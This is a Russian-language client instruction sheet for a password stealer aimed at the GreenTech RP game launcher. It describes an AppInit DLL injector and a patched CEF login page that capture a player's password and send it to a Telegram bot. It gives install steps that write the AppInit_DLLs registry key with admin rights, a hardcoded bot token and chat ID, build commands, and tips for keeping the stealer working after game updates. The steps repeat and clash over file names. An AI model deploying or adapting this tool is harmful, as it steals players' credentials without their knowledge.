# Инструкция для заказчика — GreenTech RP Stealer

Репозиторий: **https://github.com/teng0kuy/greentech-rp-stealer**

## Что это

Автоматический перехват пароля входа в GreenTech RP (лаунчер `GreenTech Launcher` +
`greentech.exe` x64 3.0.8196): AppInit-инжектор (`gtinject.dll`) + патч CEF-страницы логина
(`Entry_leak.js`). Пароль уходит в Telegram и показывается красным баннером `LEAK: ...` на экране.

- `gtcore.dll` — AppInit-модуль: worker (патчит CEF-страницу, чистит кеш, поднимает приоритет,
  ставит хук диалога) + патч CEF;
- `Entry_core.js` — патч CEF-страницы логина: при нажатии «Войти на сервер» показывает баннер
  `LEAK: <пароль>` и отправляет пароль в Telegram.

Проверено на реальном сервере: **6 успешных прогонов подряд** (2026-12-21, циклы 12–17),
из них 5 полностью автоматически; цикл 17 — на переименованной сборке (`gtcore.dll`,
`samp_core.ini`, `Entry_core.js`) — см. `proof/` и README.

## Состав репозитория

| Путь | Что это |
|---|---|
| `dist/gtinject.dll` | готовый AppInit-инжектор (worker + CEF-патч), gtinject17 |
| `cef/Entry_leak.js` | payload для CEF-страницы логина (перехват пароля → Telegram + баннер) |
| `client/install.bat`, `client/start.bat` | установка и запуск у клиента (от администратора) |
| `src/` | исходники DLL (`gt_stealer.c`, `cef_patch.c`, `inject_dll.c`) |
| `tools/` | `deploy_server.sh`, `auto3.py` (watcher авто-логина), `greentech_fast.ini` (ускоряет рендер), `verify_greentech.py`, `boost_priority.ps1`, `send_test.py`, `leak_listener.py` |
| `proof/` | скриншоты/логи успешных прогонов |
| `README.md` | технические детали, тайминги, история прогонов |

## Установка

1. Скачать репозиторий: `git clone https://github.com/teng0kuy/greentech-rp-core.git`
   (или GitHub → Code → Download ZIP).

2. Разложить файлы на машине клиента (GreenTech RP уже установлен):

```
C:\GreenTechRP\
    GreenTech Launcher.exe              (уже есть)
    gtinject14.dll                      <- dist/gtinject.dll (переименовать в gtinject14.dll)
    install.bat                         <- client/install.bat
    start.bat                           <- client/start.bat
    resources\game\samp_stealer.ini     <- создать (токен/чат заказчика)
    resources\game\greentech\cef\assets\ui\Entry_leak.js   <- cef/Entry_leak.js
```

   * Имя DLL в `client/install.bat`/`start.bat` — `gtinject14.dll`; либо переименуйте
     `dist/gtinject.dll` в `gtinject14.dll`, либо поправьте имя в обоих .bat.
   * `samp_stealer.ini` (в `resources\game\`):
     ```ini
     token=123456:AA...
     chat_id=123456789
     debug=1
     ```
   * В `Entry_leak.js` заменить зашитые токен и чат на свои:
     `bot9067867829:AAG1J7WsnXmx9Z1NkWDSD-6W3-HTcLcsVXk` → `bot<ваш_токен>`
     и `chat_id=937042473` → `chat_id=<ваш_чат>` (по одному вхождению).
   * Если ПК клиента медленный (WARP-рендер): положить `tools/greentech_fast.ini` как
     `resources\game\greentech.ini` (DrawDistance 0.2, GraphicsTier 0, AA off).
3. Запустить `start.bat` **от имени администратора** (правый клик → «Запуск от имени
   администратора»). Он прописывает `AppInit_DLLs` (HKLM) и стартует `GreenTech Launcher.exe`.
4. В лаунчере дождаться «Игра готова к запуску» → нажать «ИГРАТЬ». Дальше всё делает worker:
   патчит `Entry.js` из `Entry_leak.js`, чистит CEF-кеш, убивает лаунчер, поднимает приоритет.
5. Что должно прийти:
   * Telegram: `ONLINE` / `Hook: dialog=ok` (worker), при вводе пароля — `GT CEF AUTH: <пароль>`
     (JS) и `telegram attempt ... status=200 result=1`;
   * на экране — красный баннер `LEAK: <пароль>`;
   * логи: `resources\game\samp_stealer.log`, `C:\GreenTechRP\cef_patch.log`, `greentech.log`.

```ini
token=123456:AA...
chat_id=123456789
debug=1
```

4. В `Entry_core.js` заменить зашитые токен и чат на свои (по одному вхождению):
   * `bot9067867829:AAG1J7WsnXmx9Z1NkWDSD-6W3-HTcLcsVXk` → `bot<ваш_токен>`
   * `chat_id=937042473` → `chat_id=<ваш_chat_id>`

5. (Опционально, для слабых ПК / WARP-рендера) положить `tools/greentech_fast.ini` как
   `C:\GreenTechRP\resources\game\greentech.ini` — ускоряет рендер (кадр < 1 с).

6. Запустить `start.bat` **от имени администратора** (правый клик → «Запуск от имени
   администратора»). Он прописывает `AppInit_DLLs = <путь>\gtcore.dll` (HKLM) и запускает
   `GreenTech Launcher.exe`.

7. В лаунчере дождаться «Игра готова к запуску» → нажать «ИГРАТЬ». Дальше всё делает worker:
   копирует `Entry_core.js` → `Entry.js` (бэкап `Entry_orig.js`), чистит CEF-кеш,
   закрывает лаунчер, поднимает приоритет `greentech.exe`, ждёт вход.

## Что должно произойти

* Telegram: `ONLINE` / `Hook: dialog=ok`; при вводе пароля — `GT CEF AUTH: <пароль>`
  и `telegram attempt ... status=200 result=1`;
* на экране — красный баннер `LEAK: <пароль>`;
* логи: `C:\GreenTechRP\resources\game\samp_core.log`,
  `C:\GreenTechRP\cef_patch.log`, `greentech.log` в папке игры.

## Диагностика

* Проверить Telegram заранее:
  `python3 tools/send_test.py --token '...' --chat_id '...'`
* `samp_core.log` должен содержать: `Entry.js patched from Entry_core.js`,
  `dialog hook installed @ ...`, `telegram attempt 1 status=200 result=1`.
* Если DLL нужно обновить: загруженный через AppInit файл перезаписать нельзя — положить
  под новым именем (например `gtcore2.dll`) и поправить имя в `install.bat`/`start.bat`.

## Если игра обновилась

* `Entry.js` изменился → пересобрать `Entry_leak.js`: вставка перед `x("mod.login.auth", ...)`
  (см. README, раздел «Прогон 2026-12-20»), копию положить в
  `resources\game\greentech\cef\assets\ui\Entry_leak.js`.
* Проверить `greentech.exe`: `python3 tools/verify_greentech.py greentech.exe`; при сдвиге
  сигнатур — поправить RVA в `src/gt_stealer.c`, пересобрать `make gtinject`,
  задеплоить новым именем (загруженную через AppInit DLL перезаписать нельзя).

## Сборка (разработчик)

```sh
cd ~/projects/greentech-stealer
PATH=/home/agent/mingw64/usr/bin:$PATH make gtinject   # -> dist/gtinject.dll
```

Деплой на тестовый сервер: `tools/deploy_server.sh` (см. README).
